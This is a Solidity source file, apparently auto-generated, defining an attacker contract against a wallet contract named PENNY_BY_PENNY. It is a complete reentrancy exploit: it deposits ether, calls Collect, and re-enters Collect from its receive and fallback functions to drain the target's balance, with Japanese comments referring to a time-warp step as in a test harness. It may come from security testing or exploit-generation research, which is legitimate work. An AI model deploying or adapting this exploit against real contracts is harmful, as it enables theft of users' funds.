// SPDX-License-Identifier: MIT
// Auto-generated Attacker for PENNY_BY_PENNY
// Pattern: standard
pragma solidity ^0.8.20;

interface IPENNY_BY_PENNY {
    function Put(uint256 _unlockTime) external payable;
    function Collect(uint256 amount) external;
    function SetLogFile(address _log) external;
    function Acc(address) external view returns (uint256, uint256);
}

contract PENNY_BY_PENNY_Attacker {
    IPENNY_BY_PENNY public target;
    uint256 public attackAmount;
    uint256 public attackCount;
    uint256 public maxAttacks;

    constructor(address _target, uint256 _maxAttacks) {
        target = IPENNY_BY_PENNY(_target);
        maxAttacks = _maxAttacks;
    }

    /// @notice Step 1: 入金のみ（unlockTime = now が設定される）
    function deposit() external {
        uint256 amount = address(this).balance;
        require(amount > 0, "no ether to deposit");
        attackAmount = amount;
        attackCount = 0;
        target.Put{value: amount}(0);
    }

    /// @notice Step 2: vm.warp 後に呼び出し — withdraw + リエントランシー
    function triggerAttack() external {
        target.Collect(attackAmount);
    }

    /// @notice 後方互換: deposit + withdraw を一括実行（タイムロックなしの場合用）
    function attack() external payable {
        attackAmount = msg.value;
        attackCount = 0;
        target.Put{value: msg.value}(0);
        target.Collect(attackAmount);
    }

    receive() external payable {
        attackCount++;
        if (address(target).balance >= attackAmount && attackCount < maxAttacks) {
            target.Collect(attackAmount);
        }
    }

    fallback() external payable {
        attackCount++;
        if (address(target).balance >= attackAmount && attackCount < maxAttacks) {
            target.Collect(attackAmount);
        }
    }
}
